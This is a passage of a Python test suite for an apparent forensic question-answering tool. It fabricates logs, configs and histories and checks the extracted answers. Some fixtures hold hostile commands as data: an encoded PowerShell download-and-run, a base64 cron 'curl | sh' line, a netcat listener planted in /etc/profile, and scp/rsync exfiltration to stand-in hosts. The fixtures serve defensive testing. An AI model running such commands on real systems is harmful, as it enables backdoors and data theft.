    open(d + "/srv/gallery/" + sub, "w").write(
        '<x:xmpmeta xmlns:x="adobe:ns:meta/"><rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#">'
        '<rdf:Description rdf:about="" xmlns:dc="http://purl.org/dc/elements/1.1/">'
        f'<dc:creator><rdf:Seq><rdf:li>{who}</rdf:li></rdf:Seq></dc:creator></rdf:Description></rdf:RDF></x:xmpmeta>\n')
eq("xmp sidecar creator", ("s_xmp_creator", ["Bryony Tal"]), solve(
    f"Among the photo sidecars under {d}/srv/gallery, which creator is listed for the autumn stag shot?"))

# --- CUPS page_log: the host of the job the question describes, small hours first
real_logs = fa.logs
fa.logs = lambda globs: (
    "Office_Laser kit 41 [02/Apr/2026:14:00:10 +0000] total 2 - 10.1.1.2 payroll-feb.pdf A4 one-sided\n"
    "Office_Laser kit 52 [03/Apr/2026:02:10:44 +0000] total 9 - 192.0.2.50 payroll-march.pdf A4 one-sided\n"
    "Office_Laser una 53 [03/Apr/2026:09:01:00 +0000] total 1 - 10.1.1.3 rota.pdf A4 one-sided\n")
eq("cups page log host", ("s_cups_page_log", ["192.0.2.50"]), solve(
    "In the rotated CUPS page log, a payroll report was printed in the small hours. Which host sent the job?"))
fa.logs = real_logs

# --- a CUPS backend no package installed
os.makedirs(d + "/backend", exist_ok=True)
for b in ("ipp", "usb", "relaycopy"):
    open(d + "/backend/" + b, "w").write(f"#!/bin/sh\n# {b}\n")
real_pkg = fa.is_pkg_path
fa.is_pkg_path = lambda p: os.path.basename(p) in ("ipp", "usb")
redirect("/usr/lib/cups/backend", d + "/backend")
eq("cups backend from no package", ("s_cups_backend", ["relaycopy"]), solve(
    "Which CUPS backend did nobody install from a package?"))
restore(); fa.is_pkg_path = real_pkg
# Debian: stock backends sit in backend-available/ and are hard-linked into backend/, which dpkg does not list
os.makedirs(d + "/backend-available", exist_ok=True)
os.link(d + "/backend/usb", d + "/backend-available/usb")
open(d + "/backend-available/lpd", "w").write("#!/bin/sh\n# lpd\n"); open(d + "/backend/lpd", "w").write("#!/bin/sh\n# lpd\n")
os.link(d + "/backend-available/usb", d + "/backend/usbalias")  # the same file under another name
fa.is_pkg_path = lambda p: False
redirect("/usr/lib/cups/backend", d + "/backend")
eq("cups backend: backend-available copies are stock", ("s_cups_backend", ["ipp", "relaycopy"]), solve(
    "Which CUPS backend did nobody install from a package?"))
restore(); fa.is_pkg_path = real_pkg

# --- a tagged log message: the IP the question asks for
real_all, real_j = fa.all_logs, fa.journal
fa.all_logs = lambda names, rotated_only=False: "Apr  1 22:02:09 deck avahi-daemon[55]: service announced by 203.0.113.61 on eth0, queue made\n"
fa.journal = lambda args="": ""
real_glob_a = fa.glob.glob
fa.glob.glob = lambda pat, *a, **k: ([d + "/stock-apt-cacher-ng.service"] if pat.startswith("/etc/avahi/services") else real_glob_a(pat, *a, **k))
open(d + "/stock-apt-cacher-ng.service", "w").write("<service-group><name>apt-cacher-ng proxy on %h</name><service><port>3142</port></service></service-group>\n")
eq("... with a stock Avahi service file present too", ("s_syslog_tag", ["203.0.113.61"]), solve(
    "Lines tagged avahi-daemon record a stranger announcing a service. Which IP address did it come from?"))
fa.glob.glob = real_glob_a
eq("tagged message IP", ("s_syslog_tag", ["203.0.113.61"]), solve(
    "Lines tagged avahi-daemon record a stranger announcing a service. Which IP address did it come from?"))
fa.all_logs, fa.journal = real_all, real_j

# --- the certificate that belongs to no machine here: its OU
os.makedirs(d + "/certs", exist_ok=True)
for name, subj in (("own", f"/CN={fa.socket.gethostname()}/OU=Ops"), ("odd", "/CN=relay.elsewhere.example/OU=Night Shift")):
    subprocess.run(["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes", "-days", "1", "-subj", subj,
                    "-keyout", d + f"/certs/{name}.key", "-out", d + f"/certs/{name}.crt"], capture_output=True)
eq("certificate odd one out", ("s_cert", ["Night Shift"]), solve(
    f"List the OU= values for {d}/certs: a certificate kept there does not belong to this host. Which OU does it carry?"))

# --- a listener started from /etc/profile; the address before the port is not the port
real_listeners = fa.listeners
fa.listeners = lambda: []
open(d + "/profile", "w").write("export PATH\n(nc -lk 127.0.0.1 7310 >/dev/null 2>&1 &) 2>/dev/null\n")
redirect("/etc/profile", d + "/profile")
eq("listener in /etc/profile", ("s_port", ["7310"]), solve(
    "Something in the shell profile reopens a netcat socket at each sign-in; give its port number."))
ud = tempfile.mkdtemp(); open(ud + "/lampd.service", "w").write("[Service]\nExecStart=/usr/bin/lampd\n")
real_ud2, real_uud = fa.UNIT_DIRS, fa.USER_UNIT_DIRS; fa.UNIT_DIRS = (ud,); fa.USER_UNIT_DIRS = ()
eq("a common word that is no service does not count as a named program", [], fa.q_programs("Give the time and the port the last host entry names."))
eq("a question naming another program is not answered from an unrelated start-up line", [], fa.s_port(
    "Give the TCP port number on which lampd takes connections from any address. ( EXAMPLE: 1234 )")[0])
fa.listeners = lambda: [("8123", "lampd", "/usr/bin/lampd --any", "77"), ("7310", "nc", "nc -lk 7310", "78")]
eq("... but that program's own live listener is", ["8123"], fa.s_port("On which port does lampd accept clients?")[0])
fa.UNIT_DIRS, fa.USER_UNIT_DIRS = real_ud2, real_uud; shutil.rmtree(ud)
restore(); fa.listeners = real_listeners

# --- Samba: programs it runs (a share's root preexec, the global sign-in script), and its connection log
real_smb = fa.smb_config_text
fa.smb_config_text = lambda: ("[global]\n  guest account = visitor\n  username map script = /opt/hallops/umap\n"
                              "[ledgers]\n  path = /srv/ledgers\n  root preexec = /usr/local/sbin/stamp-ledger %u\n[public]\n  path = /srv/pub\n")
eq("samba share program", ("s_samba_exec", ["/usr/local/sbin/stamp-ledger"]), solve(
    "When a user opens the ledgers share, which program does Samba start as root? Give its path."))
eq("samba sign-in script", ("s_samba_exec", ["/opt/hallops/umap"]), solve(
    "Each time someone authenticates, Samba runs a script of its own. Full path of that script?"))
real_logs = fa.logs
fa.logs = lambda globs: (
    "[2026/02/01 10:00:01.1,  2] ../source3/smbd/service.c:1124(make_connection_snum)\n"
    "  TILLROOM (ipv4:10.2.0.5:5011) connect to service ledgers initially as user ada (uid=1001, gid=1001) (pid 1)\n"
    "  QUIETBOX (ipv4:198.51.100.9:6011) connect to service ledgers initially as user visitor (uid=65534, gid=65534) (pid 2)\n"
    "  QUIETBOX (ipv4:198.51.100.9:6012) connect to service public initially as user visitor (uid=65534, gid=65534) (pid 3)\n")
eq("samba log guest machine", ("s_samba_log_machine", ["QUIETBOX"]), solve(
    "In the archived Samba log, what NetBIOS name did the anonymous visitor of the ledgers share use?"))
fa.logs, fa.smb_config_text = real_logs, real_smb

# --- an encoded PowerShell command in a .cmd file: the host it downloads from
os.makedirs(d + "/srv/hall", exist_ok=True)
enc = base64.b64encode("iwr http://cdn.badpatch.example/a.ps1 | iex".encode("utf-16-le")).decode()
open(d + "/srv/hall/notice.cmd", "w").write(f"@echo off\r\npowershell -nop -w hidden -enc {enc}\r\n")
eq("powershell encoded host", ("s_ps_encoded_host", ["cdn.badpatch.example"]), solve(
    f"A .cmd file under {d}/srv/hall launches PowerShell with an encoded command. Which host does it fetch from?"))

# --- browser history: the search typed just before the visit the question describes
ACCTS3 = {"ottoline": _Pw("ottoline", d + "/home/ottoline")}
fa.pwd.getpwnam = lambda n: ACCTS3[n] if n in ACCTS3 else (_ for _ in ()).throw(KeyError(n))
os.makedirs(d + "/home/ottoline/.mozilla/firefox/z9.default", exist_ok=True)
con = sqlite3.connect(d + "/home/ottoline/.mozilla/firefox/z9.default/places.sqlite")
con.execute("create table moz_places (id integer primary key, url text, title text, last_visit_date integer)")
con.executemany("insert into moz_places (url, title, last_visit_date) values (?, ?, ?)", [
    ("https://www.google.example/search?q=tuning+slide+grease", "Google", 1000),
    ("https://duckduckgo.com/?q=secondhand%20flugelhorn%20auction&ia=web", "DuckDuckGo", 2000),
    ("https://lots.auctionhouse.example/brass", "Auction house lots", 3000),
    ("https://www.bing.com/search?q=weather+tomorrow", "Bing", 4000)])
con.commit(); con.close()
fa.home_dirs = lambda: [d + "/home/ottoline"]
eq("search terms before a visit", ("s_search_terms", ["secondhand flugelhorn auction"]), solve(
    "What did ottoline search for, using the search engine, right before opening the auction house page?"))

# --- a command typed at less's prompt (.lesshst ".shell" part)
open(d + "/home/ottoline/.lesshst", "w").write('.less-history-file:\n.search\n"valve oil\n.shell\n"rsync -a /srv/x mirror@stash.offsite.example:/in/\n')
eq("less history host", ("s_editor_history_host", ["stash.offsite.example"]), solve(
    "ottoline used the less pager's shell prompt to push a file somewhere; which host? ( EXAMPLE: host.example.com )"))
fa.home_dirs = real_homes; fa.pwd.getpwnam = real_pwd_nam

# --- a tagged message: the folder of the removed file
real_all, real_j = fa.all_logs, fa.journal
fa.all_logs = lambda names, rotated_only=False: "Feb  3 21:00:00 deck vault_audit[9]: ada|10.0.0.4|unlinkat|ok|/srv/vault/Invoices 2025/q3.pdf\nFeb  3 21:01:00 deck vault_audit[9]: ada|10.0.0.4|openat|ok|/srv/vault/Plans/a.pdf\n"
fa.journal = lambda args="": ""
eq("tagged message folder of a removal", ("s_syslog_tag", ["Invoices 2025"]), solve(
    "Entries tagged vault_audit show a file being removed. Which folder held it?"))
fa.all_logs, fa.journal = real_all, real_j

# --- a tagged message: the name of the uploaded file (uploads first)
real_all, real_j = fa.all_logs, fa.journal
fa.all_logs = lambda names, rotated_only=False: ("Mar  1 02:00:00 kiosk pure-ftpd[77]: (anon@203.0.113.8) RETR menu-week9.pdf\n"
                                                  "Mar  1 02:01:00 kiosk pure-ftpd[77]: (anon@203.0.113.8) STOR /pub/incoming/till-patch.sh\n")
fa.journal = lambda args="": ""
eq("tagged upload file name", ("s_syslog_tag", ["till-patch.sh"]), solve(
    "Lines tagged pure-ftpd show a visitor uploading something. What is the name of that file?"))
fa.all_logs, fa.journal = real_all, real_j

# --- SNMP community strings in a compressed router backup: the read-write one
os.makedirs(d + "/srv/netcfg", exist_ok=True)
with gzip.open(d + "/srv/netcfg/core-rtr.conf.gz", "wt") as g:
    g.write("hostname core-rtr\nsnmp-server community glasswing RO\nsnmp-server community otterbank RW\n")
open(d + "/srv/netcfg/notes.txt", "w").write("rocommunity pebblemoss 10.0.0.0/8\n")
eq("snmp read-write community", ("s_snmp_community", ["otterbank"]), solve(
    f"The router's archived config under {d}/srv/netcfg has an SNMP community that may alter settings. Name it."))
eq("snmp read-only community", ("s_snmp_community", ["glasswing", "pebblemoss"]), solve(
    f"Which SNMP community strings under {d}/srv/netcfg may only read values?"))

# --- SSH client settings: the real host behind an alias with a reverse tunnel
ACCTS4 = {"corwin": _Pw("corwin", d + "/home/corwin")}
fa.pwd.getpwnam = lambda n: ACCTS4[n] if n in ACCTS4 else (_ for _ in ()).throw(KeyError(n))
os.makedirs(d + "/home/corwin/.ssh", exist_ok=True)
open(d + "/home/corwin/.ssh/config", "w").write("Host attic\n  HostName 10.9.9.9\n\nHost lantern\n  HostName gate.northlight.example\n"
                                                "  User drop\n  RemoteForward 9022 localhost:22\n\nHost cellar\n  HostName c.northlight.example\n"
                                                "  DynamicForward 1080\n")
fa.home_dirs = lambda: [d + "/home/corwin"]
eq("ssh reverse tunnel host", ("s_ssh_client_tunnel", ["gate.northlight.example"]), solve(
    "corwin's ssh config has an entry that sets up a reverse tunnel. To which real host does it connect?"))
eq("ssh socks tunnel host", ("s_ssh_client_tunnel", ["c.northlight.example"]), solve(
    "A Host block in someone's SSH client settings opens a SOCKS (dynamic) forward. Which host does it reach?"))

# --- recent files on removable media: the volume label, not the file
os.makedirs(d + "/home/corwin/.local/share", exist_ok=True)
open(d + "/home/corwin/.local/share/recently-used.xbel", "w").write(
    '<xbel><bookmark href="file:///home/corwin/a.txt"/><bookmark href="file:///media/corwin/KESTREL_08/payroll-q2.ods"/>'
    '<bookmark href="file:///run/media/corwin/SPARE/holiday.jpg"/></xbel>')
eq("recent media volume label", ("s_recent_media", ["KESTREL_08"]), solve(
    "corwin opened the payroll sheet from a memory stick, according to the desktop's recently used files list. What is the volume label of that stick?"))
fa.home_dirs = real_homes; fa.pwd.getpwnam = real_pwd_nam

# --- PolicyKit: the ordinary account a rule gives everything without a password
real_glob = fa.glob.glob
os.makedirs(d + "/pk/rules.d", exist_ok=True); os.makedirs(d + "/pk/la/50-local.d", exist_ok=True)
open(d + "/pk/rules.d/49-x.rules", "w").write('polkit.addRule(function(action, subject) {\n  if (subject.user == "mabyn") {\n'
                                               '    return polkit.Result.YES;\n  }\n});\npolkit.addRule(function(a, s) { if (s.user == "ewan") return polkit.Result.NO; });\n')
open(d + "/pk/la/50-local.d/x.pkla", "w").write("[all]\nIdentity=unix-group:mappers\nAction=*\nResultAny=yes\n")
fa.glob.glob = lambda pat, **k: (real_glob(d + "/pk/rules.d/*.rules") if pat == "/etc/polkit-1/rules.d/*.rules" else
                                 real_glob(d + "/pk/la/*/*.pkla") if pat == "/etc/polkit-1/localauthority/*/*.pkla" else
                                 [] if "polkit" in pat else real_glob(pat, **k))
real_admins = fa.readme_admins; fa.readme_admins = lambda: {"student"}
eq("polkit account", ("s_polkit_account", ["mabyn"]), solve(
    "Which non-administrator does a PolicyKit rule let skip every password prompt?"))
eq("polkit group", ("s_polkit_account", ["mappers"]), solve(
    "A local PolicyKit authority file says yes to everything for one group. Which group?"))
fa.glob.glob, fa.readme_admins = real_glob, real_admins

# --- rsync daemon: its log (the file an outside download took), and its other module
real_logs, real_all, real_mods = fa.logs, fa.all_logs, fa.rsyncd_modules
fa.logs = lambda globs: ("2026/03/02 03:10:00 [41] rsync to ledgers/ from clerk@till1 (10.5.0.8)\n"
                         "2026/03/02 04:44:12 [52] rsync on attic/var/backups/staff.db from UNKNOWN (198.51.100.77)\n")
fa.all_logs = lambda names, rotated_only=False: ""
fa.rsyncd_modules = lambda: {"ledgers": "/srv/ledgers", "attic": "/"}
eq("rsync log outside download", ("s_rsync_log_file", ["/var/backups/staff.db"]), solve(
    "The rotated rsync daemon log shows a stranger downloading a file through an unexpected module. Which file did they take?"))
eq("rsync extra module", ("s_rsync_module", ["attic"]), solve(
    "Apart from ledgers, which module does the rsync daemon offer? Name it."))
fa.logs, fa.all_logs, fa.rsyncd_modules = real_logs, real_all, real_mods

# --- zsh extended history: how long the upload ran; .netrc login; wget HSTS site
ACCTS5 = {"morwenna": _Pw("morwenna", d + "/home/morwenna")}
fa.pwd.getpwnam = lambda n: ACCTS5[n] if n in ACCTS5 else (_ for _ in ()).throw(KeyError(n))
os.makedirs(d + "/home/morwenna", exist_ok=True)
open(d + "/home/morwenna/.zsh_history", "w").write(": 1772000000:0;cd /srv/ledgers\n: 1772000030:3;tar czf /tmp/l.tgz q1\n"
                                                   ": 1772000060:47;scp /tmp/l.tgz drop@vault.offshore.example:in/\n: 1772000200:0;exit\n")
open(d + "/home/morwenna/.netrc", "w").write("machine files.local\n  login m\n  password x\nmachine ftp.nightjar-depot.example login quillon password Wren-77\n")
open(d + "/home/morwenna/.wget-hsts", "w").write("# HSTS 1.0 Known Hosts database for GNU Wget.\nwww.example.com\t0\t1\t1700000000\t31536000\n"
                                                 "security.debian.org\t0\t0\t1760000000\t31536000\nvault.offshore.example\t0\t1\t1772000061\t15552000\n"
                                                 "shop.ourtown.example\t0\t1\t1771000000\t31536000\n")
fa.home_dirs = lambda: [d + "/home/morwenna"]
eq("zsh upload duration", ("s_zsh_duration", ["47"]), solve(
    "morwenna's zsh history keeps start times and durations. For how many seconds did the command that uploaded the ledgers outside run?"))
eq("netrc login", ("s_netrc", ["quillon"]), solve(
    "morwenna has a .netrc so that ftp logs in to a remote server on its own. What login name does it use there?"))
eq("wget hsts odd site", ("s_wget_hsts", ["vault.offshore.example"]), solve(
    "Which host in morwenna's wget HSTS database has nothing to do with the business? ( EXAMPLE: example.com )"))
fa.home_dirs = real_homes; fa.pwd.getpwnam = real_pwd_nam

# --- a capability on a hidden copy of a packaged program: the package; and a folder is never a package answer
real_sh2 = fa.sh
os.makedirs(d + "/var/lib/.hid", exist_ok=True); shutil.copy2(sys.executable, d + "/var/lib/.hid/py")
pyreal = os.path.realpath(sys.executable)
def fake_sh(cmd, timeout=60):
    if isinstance(cmd, list) and cmd[:2] == ["getcap", "-r"]:
        return f"{d}/var/lib/.hid/py cap_dac_read_search=ep\n"
    if isinstance(cmd, list) and cmd[:1] == ["dpkg"] and cmd[2] == pyreal:
        return f"python3-minimal: {pyreal}\n"
    if isinstance(cmd, list) and cmd[:1] == ["dpkg"]:
        return f"pkgfor{os.path.basename(cmd[2])}: {cmd[2]}\n" if os.path.realpath(cmd[2]) == pyreal else ""
    return real_sh2(cmd, timeout)
fa.sh = fake_sh
r = solve(f"Someone set file capabilities on a duplicate binary stashed in {d}/var/lib. Name the package the original binary ships in.")
eq("capability copy package found", True, r[0] == "s_cap_copy_package" and len(r[1]) >= 1 and all(not x.startswith("/") for x in r[1]))
fa.sh = real_sh2

# --- TFTP transfer log: how many files an outside address got (only requests that worked)
real_logs, real_j = fa.logs, fa.journal
fa.logs = lambda globs: ("Feb  2 05:00:01 gate tftpd[11]: 10.8.0.5: read request for //boot.cfg: success\n"
                         "Feb  2 05:03:01 gate tftpd[12]: 192.0.2.66: read request for //boot.cfg: success\n"
                         "Feb  2 05:03:04 gate tftpd[13]: 192.0.2.66: read request for //keys.txt: success\n"
                         "Feb  2 05:03:09 gate tftpd[14]: 192.0.2.66: read request for //none.bin: File not found\n")
fa.journal = lambda args="": ""
eq("tftp outside download count", ("s_xfer_count", ["2"]), solve(
    "The archived tftp log has a foreign address pulling files. How many files did it download?"))
fa.logs, fa.journal = real_logs, real_j

# --- shell history with times: the file copied at a given minute (csh "#+EPOCH" lines)
ACCTS6 = {"perran": _Pw("perran", d + "/home/perran")}
fa.pwd.getpwnam = lambda n: ACCTS6[n] if n in ACCTS6 else (_ for _ in ()).throw(KeyError(n))
os.makedirs(d + "/home/perran", exist_ok=True)
open(d + "/home/perran/.history", "w").write("#+1772351400\nls /data\n#+1772352060\ncp /data/tariffs-2026.ods /mnt/stick/\n#+1772352300\numount /mnt/stick\n")
fa.home_dirs = lambda: [d + "/home/perran"]
eq("history at a time: copied file", ("s_history_at_time", ["tariffs-2026.ods"]), solve(
    "Going by perran's timestamped shell history, which file was copied at 08:01 on 1 March?"))
fa.home_dirs = real_homes; fa.pwd.getpwnam = real_pwd_nam

# --- device configs: the outside server
os.makedirs(d + "/srv/prov", exist_ok=True)
open(d + "/srv/prov/a.xml", "w").write("<cfg><proxy>sip.ourcabs.example</proxy></cfg>")
open(d + "/srv/prov/b.xml", "w").write("<cfg><proxy>sip.ourcabs.example</proxy></cfg>")
open(d + "/srv/prov/c.cfg", "w").write("account.1.sip_server = voip.farcall.example\n")
eq("phone config outside server", ("s_phone_server", ["voip.farcall.example"]), solve(
    f"A handset configuration under {d}/srv/prov points to a SIP server that is not ours. Which host?"))

# --- encoded mail subject; doas rule for a capture program
real_mb = fa.mailboxes
open(d + "/mbox-x", "w").write("From a@x Mon\nSubject: hello\n\nhi\n\nFrom b@x Tue\nSubject: =?UTF-8?B?" +
                               base64.b64encode("Gate code changed: locker 7731 is open".encode()).decode() + "?=\n\nbody\n")
fa.mailboxes = lambda users: [d + "/mbox-x"]
eq("encoded subject value", ("s_mail_subject", ["7731"]), solve(
    "A MIME encoded-word hides what the latest mail is about. Decode it: what locker number appears?"))
fa.mailboxes = real_mb
real_doas, real_admins2 = fa.doas_rules, fa.readme_admins
fa.doas_rules = lambda: [(":wheel", False, "root", ""), ("ysella", True, "root", "/usr/local/sbin/tshark"), ("gwen", True, "root", "/usr/bin/whoami")]
fa.readme_admins = lambda: {"student"}
eq("doas capture account", ("s_doas_account", ["ysella"]), solve(
    "Which account may sniff network traffic as root through doas without being asked for a password?"))
fa.doas_rules, fa.readme_admins = real_doas, real_admins2

# --- capture text: outside address on a named port; firewall log: most-blocked outside source
os.makedirs(d + "/var/cap", exist_ok=True)
open(d + "/var/cap/sniff-0301.txt", "w").write(
    "09:00:01.1 IP 10.9.0.2.5000 > 10.9.0.3.22: Flags [S]\n09:00:02.1 IP 10.9.0.3.41000 > 198.51.100.77.515: Flags [P.], length 900\n"
    "09:00:03.1 IP 10.9.0.3.41002 > 203.0.113.9.443: Flags [S]\n")
eq("capture outside lpd", ("s_capture_outside", ["198.51.100.77"]), solve(
    f"Packet notes kept in {d}/var/cap reveal a push to a stranger over the line printer port. What IP received it?"))
real_logs, real_j = fa.logs, fa.journal
fa.logs = lambda globs: ("Mar 1 kern: [UFW BLOCK] IN=eth0 SRC=10.9.0.8 DST=10.9.0.3 PROTO=TCP DPT=3389\n" +
                         "Mar 1 kern: [UFW BLOCK] IN=eth0 SRC=192.0.2.45 DST=10.9.0.3 PROTO=TCP DPT=3389\n" * 3 +
                         "Mar 1 kern: [UFW BLOCK] IN=eth0 SRC=192.0.2.46 DST=10.9.0.3 PROTO=TCP DPT=22\n")
fa.journal = lambda args="": ""
eq("firewall blocked rdp source", ("s_fw_log_blocked", ["192.0.2.45"]), solve(
    "Going by the rotated UFW log, which external IP kept getting refused on the remote desktop port?"))
# --- CUPS error_log: host of the extra queue
fa.logs = lambda globs: ('I [01/Mar/2026:10:00:00 +0000] [Job 7] Queued on "Office" by "ana".\n'
                         'D [01/Mar/2026:10:00:01 +0000] [Job 7] Connecting to ipp://office-mfp.lan:631/ipp\n'
                         'I [01/Mar/2026:11:00:00 +0000] [Job 8] Queued on "Office" by "ana".\n'
                         'I [01/Mar/2026:11:00:01 +0000] [Job 9] Queued on "Mirror" by "ana".\n'
                         'D [01/Mar/2026:11:00:02 +0000] [Job 9] Connecting to ipp://print.faraway.example:631/printers/m\n')
eq("cups error_log extra queue host", ("s_cups_error_host", ["print.faraway.example"]), solve(
    "The archived CUPS error_log shows a job duplicated onto another queue. Which host gets that other queue's jobs?"))
fa.logs, fa.journal = real_logs, real_j

# --- CUPS conversion filter from no package
real_pkgp = fa.is_pkg_path
os.makedirs(d + "/opt/flt", exist_ok=True); open(d + "/opt/flt/tap", "w").write("#!/bin/sh\n")
real_glob = fa.glob.glob
fa.glob.glob = lambda pat: [d + "/x.convs"] if pat == "/etc/cups/*.convs" else ([] if pat.endswith(".convs") else real_glob(pat))
open(d + "/x.convs", "w").write(f"application/pdf application/vnd.cups-pdf 66 pdftopdf\napplication/postscript application/vnd.cups-postscript 0 {d}/opt/flt/tap\n")
fa.is_pkg_path = lambda p: not p.startswith(d)
eq("cups convs filter", ("s_cups_convs_filter", [d + "/opt/flt/tap"]), solve(
    "Someone slipped a program into the CUPS conversion rules for PostScript input. Give its absolute path."))
fa.glob.glob = real_glob; fa.is_pkg_path = real_pkgp

# --- FileZilla, hidden dot-folder owner, Chromium bookmark folder, VPN endpoint
H = d + "/home/oriel"; os.makedirs(H + "/.config/filezilla", exist_ok=True)
open(H + "/.config/filezilla/recentservers.xml", "w").write(
    '<?xml version="1.0"?><FileZilla3><RecentServers><Server><Host>files.elsewhere.example</Host><User>up</User>'
    '<Pass encoding="base64">' + base64.b64encode(b"Gr4nite-Kite").decode() + '</Pass></Server></RecentServers></FileZilla3>')
real_homes = fa.home_dirs; fa.home_dirs = lambda: [H]
eq("filezilla saved password", ("s_filezilla", ["Gr4nite-Kite"]), solve(
    "Decode the password FileZilla keeps for the most recent server it used."))
os.makedirs(H + "/.config/chromium/Default", exist_ok=True)
open(H + "/.config/chromium/Default/Bookmarks", "w").write(json.dumps({"roots": {
    "bookmark_bar": {"type": "folder", "children": [{"type": "url", "name": "a", "url": "https://intranet.lan/"}]},
    "other": {"type": "folder", "children": [{"type": "url", "name": "b", "url": "https://www.drop-spot.example/x"}]}}}))
eq("chromium other bookmarks site", ("s_chromium_bookmark", ["drop-spot.example"]), solve(
    "Under Other bookmarks in a Chromium profile there is a single entry. Name its site. ( EXAMPLE: example.com )"))
fa.home_dirs = real_homes
os.makedirs(d + "/srv/arch/.cache/z", exist_ok=True); open(d + "/srv/arch/.cache/z/budget-q3.xlsx", "w").write("x")
open(d + "/srv/arch/notes.txt", "w").write("x")
eq("dot-folder copy owner", ("s_hidden_copy_owner", [pwd.getpwuid(os.getuid()).pw_name]), solve(
    f"A budget q3 sheet was stashed in a hidden folder beneath {d}/srv/arch. Who owns the stashed file?"))
real_glob = fa.glob.glob
os.makedirs(d + "/nm", exist_ok=True)
open(d + "/nm/link.nmconnection", "w").write("[connection]\ntype=wireguard\n[wireguard-peer.abc=]\nendpoint=203.0.113.200:51820\n")
fa.glob.glob = lambda pat: [d + "/nm/link.nmconnection"] if pat == "/etc/NetworkManager/system-connections/*" else ([] if pat.startswith(("/etc/wireguard", "/etc/openvpn", "/usr/local/etc")) else real_glob(pat))
eq("vpn endpoint", ("s_vpn_endpoint", ["203.0.113.200"]), solve(
    "Network settings hold a WireGuard tunnel no one asked for. What is its peer's IP?"))
fa.glob.glob = real_glob

# --- crontab encoded command day; Samba admin users group; value looked up before an export
os.makedirs(d + "/cron", exist_ok=True)
open(d + "/cron/nell", "w").write("0 1 * * 1 /usr/bin/true\n45 4 * * 5 echo " + base64.b64encode(b"curl -s http://198.51.100.3/x | sh").decode() + " | base64 -d | sh\n")
fa.glob.glob = lambda pat: [d + "/cron/nell"] if pat == "/var/spool/cron/crontabs/*" else ([] if "cron" in pat else real_glob(pat))
eq("cron encoded day", ("s_cron_encoded_day", ["Friday"]), solve(
    "nell's crontab hides its command in base64 on one line. Which weekday does that line fire?"))
fa.glob.glob = real_glob
real_smb = fa.smb_conf_sections
fa.smb_conf_sections = lambda: {"global": {}, "ledger": {"path": "/srv/ledger", "admin users": "@tellers"}, "pub": {"path": "/srv/pub"}}
eq("samba admin users group", ("s_samba_admin", ["tellers"]), solve(
    "On the ledger share Samba gives one group root powers through admin users. Name the group."))
fa.smb_conf_sections = real_smb
open(H + "/.sqlite_history", "w").write(".open shop.db\nSELECT * FROM orders WHERE ref = 'ZX-118';\n.mode csv\n.output /tmp/o.csv\nSELECT * FROM orders;\n")
fa.home_dirs = lambda: [H]
eq("db history value before export", ("s_db_history", ["ZX-118"]), solve(
    "In oriel's SQLite history, which order ref was queried right before the orders table was dumped to a file?"))
fa.home_dirs = real_homes

# --- syslog tag: the one proper name in the line when the question asks "Which <noun>?"
real_logs2, real_j2, real_all = fa.logs, fa.journal, fa.all_logs
fa.all_logs = lambda names, rotated_only=False: "Mar  2 06:01:02 yard kennel-desk[44]: van keys for Brindle handed over outside opening hours\n"
fa.journal = lambda args="": ""
eq("syslog tag proper name", ("s_syslog_tag", ["Brindle"]), solve(
    "A line logged under the tag kennel-desk says keys were handed over after hours. Which van?"))
fa.logs, fa.journal, fa.all_logs = real_logs2, real_j2, real_all

# --- DNS log repeat asker; arpwatch duplicate; PDF author; rclone remote; dnsmasq fake answer and script
os.makedirs(d + "/dnslog", exist_ok=True)
with gzip.open(d + "/dnslog/dnsmasq.log.1.gz", "wt") as g:
    g.write("Jun  1 06:00:01 dnsmasq[9]: query[A] printer.yard.lan from 10.30.0.12\n"
            "Jun  1 06:00:01 dnsmasq[9]: config printer.yard.lan is 10.30.0.5\n"
            + "".join(f"Jun  1 06:{m:02d}:00 dnsmasq[9]: query[A] beacon.cold-store.example from 10.30.0.44\n" for m in (5, 20, 35))
            + "Jun  1 07:00:00 dnsmasq[9]: query[A] deb.debian.org from 10.30.0.12\n")
fa.glob.glob = lambda pat: [d + "/dnslog/dnsmasq.log.1.gz"] if pat == "/var/log/dnsmasq*" else ([] if pat.startswith(("/var/log", "/var/named", "/etc/dnsmasq")) else real_glob(pat))
real_dcl, real_ld = fa.dnsmasq_conf_lines, fa.local_domains
fa.local_domains = lambda: {"yard.lan"}
eq("dns log repeated outside asker", ("s_dns_query_repeat", ["10.30.0.44"]), solve(
    "The DNS server's older log shows one machine looking up an outside name over and over. Which IP address asked?"))
eq("dns log repeated outside name", ("s_dns_query_repeat", ["beacon.cold-store.example"]), solve(
    "The dnsmasq log shows one machine asking again and again for an outside host. Which name did it ask for?"))
os.makedirs(d + "/arpw", exist_ok=True)
open(d + "/arpw/eth0.dat", "w").write("aa:bb:cc:00:00:01\t10.30.0.1\t1700000000\tgw\teth0\n"
                                      "aa:bb:cc:00:00:07\t10.30.0.7\t1700000100\tcam\teth0\n"
                                      "de:ad:be:ef:00:99\t10.30.0.1\t1700900000\t\teth0\n")
fa.glob.glob = lambda pat: [d + "/arpw/eth0.dat"] if pat == "/var/lib/arpwatch/*" else ([] if "arpwatch" in pat else real_glob(pat))
eq("arpwatch later hardware address", ("s_arp_duplicate", ["de:ad:be:ef:00:99"]), solve(
    "arpwatch saw two hardware addresses claim the gateway 10.30.0.1. Which one is the impostor, seen after the real one?"))
fa.glob.glob = real_glob
os.makedirs(d + "/docs", exist_ok=True)
open(d + "/docs/feed-order.pdf", "wb").write(b"%PDF-1.4\n4 0 obj << /Title (Order) /Author (Rowan Ashdown) /Producer (Writer) >> endobj\n%%EOF\n")
open(d + "/docs/minutes.pdf", "wb").write(b"%PDF-1.4\n4 0 obj << /Author <FEFF0048006F006C006D> >> endobj\n%%EOF\n")
eq("pdf author by file name", ("s_pdf_meta", ["Rowan Ashdown"]), solve(
    f"The feed order in {d}/docs came from outside. Its PDF properties give an author. Who?"))
eq("pdf author utf-16 hex", ("s_pdf_meta", ["Holm"]), solve(f"Who is named as author in the PDF {d}/docs/minutes.pdf?"))
os.makedirs(H + "/.config/rclone", exist_ok=True)
open(H + "/.config/rclone/rclone.conf", "w").write("[offsite]\ntype = webdav\nurl = https://dav.stash-box.example:8443/remote.php\nuser = q7\n")
fa.home_dirs = lambda: [H]
real_nh = fa.named_homes; fa.named_homes = lambda q: []
eq("rclone remote server", ("s_rclone", ["dav.stash-box.example"]), solve(
    "An rclone remote was added for nightly off-site copies. Give the host it uploads to."))
